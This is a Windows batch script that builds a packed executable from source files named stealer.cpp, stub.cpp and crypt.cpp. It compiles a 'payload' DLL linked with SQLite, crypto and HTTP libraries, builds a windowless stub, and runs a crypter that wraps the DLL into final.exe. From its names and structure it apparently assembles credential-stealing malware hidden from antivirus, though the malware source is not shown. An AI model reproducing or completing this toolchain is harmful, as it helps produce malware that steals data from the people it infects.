@echo off
setlocal
cd /d "%~dp0"

REM ---- preflight ----
for %%F in (sqlite3.c sqlite3.h res.rc app.manifest stealer.cpp stub.cpp crypt.cpp common.h zipstore.h) do (
    if not exist "%%F" ( echo [X] missing %%F & goto fail )
)
where cl.exe >nul 2>&1 || ( echo [X] cl.exe not found - use "x64 Native Tools Command Prompt for VS". & goto fail )
where rc.exe >nul 2>&1 || ( echo [X] rc.exe not found - use the Native Tools prompt. & goto fail )

REM ---- clear stale output ----
del /q *.obj *.res stealer.dll stub.exe final.exe 2>nul

set CFLAGS=/nologo /O2 /MT /GS- /std:c++17 /DNDEBUG /D_CRT_SECURE_NO_WARNINGS /D_WIN32_WINNT=0x0A00
set SQLFLAGS=/nologo /O2 /MT /DNDEBUG /DSQLITE_THREADSAFE=0 /DSQLITE_OMIT_LOAD_EXTENSION /DSQLITE_OMIT_DEPRECATED /DSQLITE_OMIT_DESERIALIZE

echo [1/7] payload
cl %CFLAGS% /c stealer.cpp /Fo:stealer.obj || goto fail

echo [2/7] sqlite  (1-3 minutes, do not close the window)
cl %SQLFLAGS% /c sqlite3.c /Fo:sqlite3.obj || goto fail

echo [3/7] dll
link /nologo /DLL /OUT:stealer.dll /OPT:REF /OPT:ICF stealer.obj sqlite3.obj kernel32.lib user32.lib advapi32.lib bcrypt.lib crypt32.lib ole32.lib shell32.lib winhttp.lib ws2_32.lib || goto fail

echo [4/7] resources
rc /nologo res.rc || goto fail

echo [5/7] stub
cl %CFLAGS% /c stub.cpp /Fo:stub.obj || goto fail

echo [6/7] link
link /nologo /OUT:stub.exe /SUBSYSTEM:WINDOWS /ENTRY:WinMainCRTStartup /OPT:REF /OPT:ICF stub.obj res.res kernel32.lib bcrypt.lib user32.lib || goto fail

echo [7/7] crypt
cl /nologo /O2 /MT crypt.cpp /Fe:crypt.exe /link bcrypt.lib || goto fail
crypt.exe stub.exe stealer.dll || goto fail

del /q *.obj *.res 2>nul

REM ---- verify ----
if not exist final.exe ( echo [X] final.exe not produced & goto fail )
for %%A in (stealer.dll stub.exe final.exe) do echo   %%~A : %%~zA bytes
echo.
echo   DONE - final.exe ready
exit /b 0

:fail
echo.
echo BUILD FAILED - fix the line above and rerun.
exit /b 1